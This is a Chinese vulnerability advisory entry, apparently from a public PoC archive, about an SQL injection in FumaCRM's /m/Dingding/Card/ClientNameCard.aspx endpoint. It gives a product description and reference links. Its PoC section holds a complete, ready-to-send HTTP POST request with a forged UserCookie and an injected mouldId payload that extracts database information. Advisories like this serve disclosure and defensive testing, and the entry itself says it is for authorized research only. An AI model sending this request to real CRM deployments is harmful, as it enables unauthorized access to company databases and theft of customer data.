---
title: 孚盟云 CRM /m/Dingding/Card/ClientNameCard.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/dOmlvIwRoPIZyVMWX8DslmL59Qbe5yUs-MF49OM167m-7_cyyaZ2Ze3udS6YuR4e4DZzCKylRIDCWcTqaIlfxw2YLkHLtdIf97P3MuAnjHtzvQP1xpoIrIA
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Card-ClientNameCard-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-AddInquiry-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-DingHandler-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-CustomizeReport-CustomizeReportSelectMould-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-PriceList-sqli.html
- https://stack.chaitin.com/vuldb/detail/5d597ea5-4955-4559-ad7d-6849aac9d112
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5
---

# 孚盟云 CRM /m/Dingding/Card/ClientNameCard.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dOmlvIwRoPIZyVMWX8DslmL59Qbe5yUs-MF49OM167m-7_cyyaZ2Ze3udS6YuR4e4DZzCKylRIDCWcTqaIlfxw2YLkHLtdIf97P3MuAnjHtzvQP1xpoIrIA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

孚盟云CRM（FumaCRM）是上海孚盟软件有限公司推出的一款面向外贸企业的客户关系管理系统，提供客户管理、销售管理、邮件营销、订单管理等核心功能，广泛应用于外贸、制造、商贸等行业。孚盟云CRM的 /m/Dingding/Card/ClientNameCard.aspx 接口存在SQL注入漏洞，攻击者可通过 mouldId 构造恶意SQL语句，获取数据库敏感信息。

## PoC

```http
POST /m/Dingding/Card/ClientNameCard.aspx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 25
User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.2309.372 Safari/537.36
Connection: close
Cookie: UserCookie={"empId":"1","corpId": "1"}
Accept-Encoding: gzip

mouldId=admin'-1/user-- -
```

独立文件：[`pocs/2026/2026_孚盟云-crm-m-dingding-card-clientnamecard-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云-crm-m-dingding-card-clientnamecard-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/fumacrm-Dingding-Card-ClientNameCard-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-AddInquiry-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-DingHandler-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-CustomizeReport-CustomizeReportSelectMould-sqli.html
- https://mrxn.net/jswz/fumacrm-Dingding-PriceList-sqli.html
- https://stack.chaitin.com/vuldb/detail/5d597ea5-4955-4559-ad7d-6849aac9d112
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5
